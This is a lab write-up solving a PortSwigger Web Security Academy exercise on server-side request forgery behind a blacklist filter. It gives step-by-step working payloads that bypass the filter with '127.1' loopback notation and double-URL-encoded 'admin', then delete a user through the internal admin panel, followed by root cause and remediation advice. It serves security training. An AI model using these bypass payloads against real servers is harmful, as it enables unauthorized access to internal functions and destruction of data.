# Lab 09 — SSRF with blacklist-based input filter

**Category:** Server-Side Request Forgery (SSRF)  
**Difficulty:** Practitioner  
**Status:** ✅ Solved

## Target
PortSwigger Web Security Academy  
https://portswigger.net/web-security/ssrf/lab-ssrf-with-blacklist-filter

## Vulnerability
The product stock checker sends a server-side request to a URL supplied in the `stockApi` POST parameter. The server fetches whatever URL is provided, allowing SSRF. A blacklist blocks obvious internal targets (`127.0.0.1`, `localhost`) and the keyword `admin`, but it can be bypassed with alternative IP notation and double-URL-encoding.

- **Endpoint:** `POST /product/stock`
- **Parameter:** `stockApi` (a full URL the server fetches)
- **Goal:** reach `http://localhost/admin` and delete the user `carlos`.

## Steps

1. Intercepted the stock-check request in Burp and sent it to Repeater. Original `stockApi` value:
   ```
   http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
   ```

2. `stockApi=http://127.0.0.1/` → **"External stock check blocked for security reasons"** (blacklist blocks `127.0.0.1`/`localhost`).

3. `stockApi=http://127.1/` → **200**, returned the application home page — the short form `127.1` bypasses the localhost blacklist and reaches the loopback interface.

4. `stockApi=http://127.1/admin` → **blocked** (the keyword `admin` is also filtered).

5. `stockApi=http://127.1/%2561dmin` → **200, admin panel HTML** with user delete links. `%2561` decodes once to `%61` (filter does not match `admin`), then again to `a`, yielding `admin`.

6. `stockApi=http://127.1/%2561dmin/delete?username=carlos` → **carlos deleted** → lab **Solved**.

## Final Payload
```
stockApi=http://127.1/%2561dmin/delete?username=carlos
```

## Result / Evidence
The server made an internal request to its own admin panel on the loopback interface and deleted user `carlos`, bypassing both blacklist rules.

Screenshot: screenshots/09_ssrf_1_solved.png

## Root Cause
The server fetches a user-supplied URL and relies on a blacklist of forbidden strings. Blacklists are easily bypassed: alternative IP representations (`127.1`, `2130706433`, `0`) evade host checks, and URL-encoding layers evade keyword checks.

## Remediation
- Use an allow-list of permitted hosts/URLs instead of a blacklist.
- Resolve and validate the target host; block loopback, link-local, and private IP ranges (and all alternative notations).
- Fully decode input before validation and reject anything not on the allow-list.
- Disable unnecessary redirects and restrict the URL scheme.<img width="1917" height="1126" alt="9" src="https://github.com/user-attachments/assets/c44cdb15-b9f7-4f8c-8848-6cf83863e7b6" />
